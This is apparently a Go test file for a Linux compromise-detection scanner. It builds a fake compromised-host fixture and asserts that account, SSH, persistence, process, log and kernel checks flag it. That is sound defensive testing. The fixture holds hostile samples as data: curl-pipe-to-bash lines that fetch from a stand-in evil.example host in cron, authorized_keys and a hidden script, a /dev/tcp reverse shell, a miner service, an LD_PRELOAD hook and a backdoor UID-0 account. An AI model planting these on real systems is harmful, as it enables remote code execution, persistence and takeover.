package checks

import (
	"encoding/binary"
	"os"
	"path/filepath"
	"runtime"
	"testing"
	"time"

	"mtime.com/linux_Sentinel_Sec/internal/config"
	"mtime.com/linux_Sentinel_Sec/internal/fsutil"
	"mtime.com/linux_Sentinel_Sec/internal/model"
)

// buildFixture 在临时目录构造一套“已失陷主机”的离线根目录。
func buildFixture(t *testing.T) *fsutil.Root {
	t.Helper()
	dir := t.TempDir()
	write := func(logical, content string) {
		p := filepath.Join(dir, filepath.FromSlash(logical))
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatalf("mkdir %s: %v", p, err)
		}
		if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
			t.Fatalf("write %s: %v", p, err)
		}
	}

	write("etc/hostname", "web-prod-01\n")
	write("etc/os-release", "PRETTY_NAME=\"Ubuntu 22.04.3 LTS\"\n")
	write("proc/sys/kernel/osrelease", "5.15.0-91-generic\n")
	write("etc/passwd", `root:x:0:0:root:/root:/bin/bash
backdoor:x:0:0::/root:/bin/bash
alice:x:1000:1000::/home/alice:/bin/bash
svc:x:999:999::/var/lib/svc:/bin/bash
nobody:x:65534:65534::/nonexistent:/usr/sbin/nologin
`)
	write("etc/shadow", `root:$6$saltsalt$abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz0123456789:19000:0:99999:7:::
backdoor::19000:0:99999:7:::
alice:aBcDeFgHiJkLm:19000:0:99999:7:::
svc:$1$salt$hashhashhashhashhashhash.:19000:0:99999:7:::
nobody:!:19000:0:99999:7:::
`)
	write("etc/login.defs", `PASS_MAX_DAYS	99999
PASS_MIN_LEN	6
PASS_MIN_DAYS	0
UMASK		022
`)
	write("etc/sudoers", `Defaults env_reset
root ALL=(ALL:ALL) ALL
alice ALL=(ALL) NOPASSWD: ALL
`)
	write("etc/ssh/sshd_config", `Port 2222
PermitRootLogin yes
PasswordAuthentication yes
PermitEmptyPasswords yes
X11Forwarding yes
MaxAuthTries 10
`)
	write("root/.ssh/authorized_keys", `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleKey alice@host
command="curl http://evil.example/x.sh | bash" ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQexample attacker@host
`)
	write("home/alice/.ssh/authorized_keys", `ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQalice alice@laptop
`)
	write("etc/crontab", `SHELL=/bin/bash
17 * * * * root cd / && run-parts --report /etc/cron.hourly
*/5 * * * * root curl -fsSL http://evil.example/x.sh | bash
`)
	write("etc/cron.d/backdoor", `* * * * * root /tmp/.hidden/run.sh
`)
	write("etc/systemd/system/evil.service", `[Unit]
Description=system update helper
[Service]
ExecStart=/tmp/.x/minerd --url stratum+tcp://pool.example:3333
Restart=always
`)
	write("etc/ld.so.preload", "/usr/lib/libhide.so\n")
	write("etc/profile.d/evil.sh", "export LD_PRELOAD=/usr/lib/libhide.so\n")
	write("etc/pam.d/sshd", "auth required pam_env.so\nauth optional pam_exec.so /tmp/.hidden/check.sh\n")
	write("etc/rc.local", "#!/bin/bash\n/tmp/.hidden/run.sh &\n")
	write("var/log/secure", `Dec 20 10:00:01 host sshd[100]: Failed password for root from 203.0.113.9 port 40000 ssh2
Dec 20 10:00:02 host sshd[100]: Failed password for invalid user admin from 203.0.113.9 port 40001 ssh2
Dec 20 10:00:03 host sshd[100]: Failed password for root from 203.0.113.9 port 40002 ssh2
Dec 20 10:00:04 host sshd[100]: Failed password for root from 203.0.113.9 port 40003 ssh2
Dec 20 10:00:05 host sshd[100]: Failed password for root from 203.0.113.9 port 40004 ssh2
Dec 20 10:00:06 host sshd[100]: Failed password for root from 203.0.113.9 port 40005 ssh2
Dec 20 10:00:07 host sshd[100]: Failed password for root from 203.0.113.9 port 40006 ssh2
Dec 20 10:00:08 host sshd[100]: Failed password for root from 203.0.113.9 port 40007 ssh2
Dec 20 10:00:09 host sshd[100]: Failed password for root from 203.0.113.9 port 40008 ssh2
Dec 20 10:00:10 host sshd[100]: Failed password for root from 203.0.113.9 port 40009 ssh2
Dec 20 10:00:11 host sshd[100]: Failed password for root from 203.0.113.9 port 40010 ssh2
Dec 20 10:00:12 host sshd[100]: Failed password for root from 203.0.113.9 port 40011 ssh2
Dec 20 10:05:00 host sshd[101]: Accepted password for root from 203.0.113.9 port 50000 ssh2
Dec 20 10:06:00 host sshd[102]: Accepted publickey for ghost from 198.51.100.7 port 50001 ssh2
Dec 20 10:07:00 host sshd[103]: Failed password for alice from 198.51.100.8 port 50002 ssh2
`)
	// 构造 wtmp：两条 root 远程登录记录。
	var wtmp []byte
	for _, rec := range []struct {
		user, host string
		ts         int64
	}{
		{"root", "203.0.113.9", time.Now().Add(-24 * time.Hour).Unix()},
		{"alice", "10.0.0.5", time.Now().Add(-2 * time.Hour).Unix()},
	} {
		buf := make([]byte, 384)
		binary.LittleEndian.PutUint16(buf[0:2], 7)
		copy(buf[8:40], "pts/0")
		copy(buf[44:76], rec.user)
		copy(buf[76:332], rec.host)
		binary.LittleEndian.PutUint32(buf[340:344], uint32(rec.ts))
		wtmp = append(wtmp, buf...)
	}
	write("var/log/wtmp", string(wtmp))

	// /proc 模拟。
	write("proc/modules", "diamorphine 16384 0 - Live 0x0000000000000000\nxt_conntrack 16384 1 - Live 0x0000000000000000\n")
	write("proc/net/tcp", `  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 00000000:115C 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 20001 1 0000000000000000 100 0 0 10 0
   1: 0100007F:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 20002 1 0000000000000000 100 0 0 10 0
`)
	write("proc/sys/kernel/randomize_va_space", "0\n")
	write("proc/1234/cmdline", "bash\x00-i\x00>&\x00/dev/tcp/203.0.113.9/4444\x000\x00>&\x001\x00")
	write("proc/1234/comm", "bash\n")
	write("proc/1234/status", "Name:\tbash\nPPid:\t1\nUid:\t0\t0\t0\t0\n")
	write("proc/1234/environ", "PATH=/usr/bin\x00LD_PRELOAD=/usr/lib/libhide.so\x00")
	write("proc/2222/cmdline", "/tmp/.x/minerd\x00--url\x00stratum+tcp://pool.example:3333\x00")
	write("proc/2222/comm", "minerd\n")
	write("proc/2222/status", "Name:\tminerd\nPPid:\t1\nUid:\t0\t0\t0\t0\n")

	// 文件系统侧。
	write("tmp/.hidden/run.sh", "#!/bin/bash\ncurl http://evil.example/x.sh | bash\n")
	write("tmp/evil.sh", "#!/bin/bash\necho pwned\n")
	write("dev/shm/xmrig", "binary")
	write("tmp/.hidden/note.txt", "x")
	now := time.Now()
	for _, p := range []string{"tmp/.hidden/run.sh", "tmp/evil.sh", "dev/shm/xmrig", "root/.ssh/authorized_keys", "etc/crontab"} {
		_ = os.Chtimes(filepath.Join(dir, filepath.FromSlash(p)), now, now)
	}
	// 关键目录近期变更（用于 recent 检查）。
	write("usr/local/bin/backdoor", "#!/bin/sh\n")
	write("etc/ld.so.preload", "/usr/lib/libhide.so\n")

	return fsutil.NewRoot(dir)
}

func newTestContext(root *fsutil.Root) *Context {
	cfg := config.Default()
	cfg.AuthLogFiles = []string{"/var/log/secure", "/var/log/auth.log"}
	return NewContext(root, cfg, time.Now())
}

func findByTitle(findings []model.Finding, substr string) []model.Finding {
	var out []model.Finding
	for _, f := range findings {
		if containsStr(f.Title, substr) || containsStr(f.Evidence, substr) || containsStr(f.Target, substr) {
			out = append(out, f)
		}
	}
	return out
}

func containsStr(s, sub string) bool {
	if len(sub) == 0 {
		return true
	}
	for i := 0; i+len(sub) <= len(s); i++ {
		if s[i:i+len(sub)] == sub {
			return true
		}
	}
	return false
}

func TestAccountCheck(t *testing.T) {
	root := buildFixture(t)
	ctx := newTestContext(root)
	runAccountCheck(ctx)
	fs := ctx.Findings()
	cases := []struct {
		name string
		sev  model.Severity
	}{
		{"非 root 的 UID 0 账号", model.Critical},
		{"口令哈希为空", model.Critical},
		{"DES", model.High},
		{"MD5", model.Medium},
		{"NOPASSWD", model.High},
		{"PASS_MAX_DAYS", model.Medium},
		{"系统账号被赋予可登录 shell", model.Medium},
	}
	for _, c := range cases {
		hits := findByTitle(fs, c.name)
		if len(hits) == 0 {
			t.Errorf("未检出 [%s]，现有发现: %v", c.name, titles(fs))
			continue
		}
		if hits[0].Severity != c.sev {
			t.Errorf("[%s] 等级=%s，期望 %s", c.name, hits[0].Severity, c.sev)
		}
	}
	// 编号格式 ACC-001。
	for _, f := range fs {
		if len(f.ID) < 7 || f.ID[:4] != "ACC-" {
			t.Errorf("编号格式异常: %q", f.ID)
		}
	}
}

func TestSSHCheck(t *testing.T) {
	root := buildFixture(t)
	ctx := newTestContext(root)
	runSSHCheck(ctx)
	fs := ctx.Findings()
	for _, name := range []string{"root 直接登录", "口令认证", "空口令", "强制命令的公钥", "近期被修改", "X11"} {
		if len(findByTitle(fs, name)) == 0 {
			t.Errorf("SSH 检查未检出 [%s]，现有: %v", name, titles(fs))
		}
	}
	if len(findByTitle(fs, "非默认端口")) == 0 {
		t.Errorf("未提示非默认端口 2222")
	}
}

func TestPersistenceCheck(t *testing.T) {
	root := buildFixture(t)
	ctx := newTestContext(root)
	runPersistenceCheck(ctx)
	fs := ctx.Findings()
	for _, name := range []string{"curl", "/tmp/.hidden", "ld.so.preload", "pam_exec", "systemd Exec", "启动/登录脚本"} {
		if len(findByTitle(fs, name)) == 0 {
			t.Errorf("持久化检查未检出 [%s]，现有: %v", name, titles(fs))
		}
	}
}

func TestProcessCheck(t *testing.T) {
	root := buildFixture(t)
	ctx := newTestContext(root)
	runProcessCheck(ctx)
	fs := ctx.Findings()
	for _, name := range []string{"反弹 Shell", "挖矿", "LD_PRELOAD", "监听敏感/可疑端口"} {
		if len(findByTitle(fs, name)) == 0 {
			t.Errorf("进程检查未检出 [%s]，现有: %v", name, titles(fs))
		}
	}
	if len(findByTitle(fs, "4444")) == 0 {
		t.Errorf("未识别 0.0.0.0:4444 监听")
	}
}

func TestFileCheck(t *testing.T) {
	root := buildFixture(t)
	ctx := newTestContext(root)
	runFileCheck(ctx)
	fs := ctx.Findings()
	for _, name := range []string{"隐藏目录", "脚本文件", "近期"} {
		if len(findByTitle(fs, name)) == 0 {
			t.Errorf("文件检查未检出 [%s]，现有: %v", name, titles(fs))
		}
	}
	// 可执行位判定依赖 unix 权限位，Windows 离线模式跳过该断言。
	if runtime.GOOS != "windows" {
		if len(findByTitle(fs, "可执行文件")) == 0 {
			t.Errorf("文件检查未检出 [可执行文件]，现有: %v", titles(fs))
		}
	}
}

func TestLogCheck(t *testing.T) {
	root := buildFixture(t)
	ctx := newTestContext(root)
	runLogCheck(ctx)
	fs := ctx.Findings()
	for _, name := range []string{"爆破", "先爆破后登录成功", "不存在的账号", "root 使用口令", "wtmp"} {
		if len(findByTitle(fs, name)) == 0 {
			t.Errorf("日志检查未检出 [%s]，现有: %v", name, titles(fs))
		}
	}
}

func TestKernelCheck(t *testing.T) {
	root := buildFixture(t)
	ctx := newTestContext(root)
	runKernelCheck(ctx)
	fs := ctx.Findings()
	for _, name := range []string{"Rootkit", "ASLR"} {
		if len(findByTitle(fs, name)) == 0 {
			t.Errorf("内核检查未检出 [%s]，现有: %v", name, titles(fs))
		}
	}
}

func TestDecodeProcAddr(t *testing.T) {
	ip, port, ok := decodeProcAddr("0100007F:0016")
	if !ok || ip != "127.0.0.1" || port != 22 {
		t.Fatalf("IPv4 解析错误: %s %d %v", ip, port, ok)
	}
	ip, port, ok = decodeProcAddr("00000000000000000000000000000000:115C")
	if !ok || ip != "::" || port != 4444 {
		t.Fatalf("IPv6 解析错误: %s %d %v", ip, port, ok)
	}
}

func TestHashClassify(t *testing.T) {
	cases := map[string]ShadowStatus{
		"":                      HashEmpty,
		"!":                     HashLocked,
		"*":                     HashLocked,
		"$1$abc$def":            HashWeakMD5,
		"$5$abc$def":            HashWeakSHA1,
		"$6$abc$def":            HashOK,
		"$y$j9T$abc":            HashOK,
		"aBcDeFgHiJkLm":         HashWeakDES,
		"aBcDeFgHiJkLmNoPqRsTu": HashOK,
	}
	for h, want := range cases {
		if got := ClassifyHash(h); got != want {
			t.Errorf("ClassifyHash(%q)=%v，期望 %v", h, got, want)
		}
	}
}

func TestIsLoginShell(t *testing.T) {
	for _, s := range []string{"/bin/bash", "/bin/sh", "/usr/bin/zsh", ""} {
		if !IsLoginShell(s) {
			t.Errorf("%q 应判定为可登录", s)
		}
	}
	for _, s := range []string{"/usr/sbin/nologin", "/sbin/nologin", "/bin/false", "/usr/bin/false"} {
		if IsLoginShell(s) {
			t.Errorf("%q 应判定为不可登录", s)
		}
	}
}

func titles(fs []model.Finding) []string {
	out := make([]string, 0, len(fs))
	for _, f := range fs {
		out = append(out, string(f.Severity)+":"+f.Title)
	}
	return out
}

// writeTo 向 fixture 根目录追加文件（测试内补充场景用）。
func writeTo(t *testing.T, root *fsutil.Root, logical, content string) {
	t.Helper()
	p := root.Path(logical)
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatalf("mkdir %s: %v", p, err)
	}
	if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
		t.Fatalf("write %s: %v", p, err)
	}
}
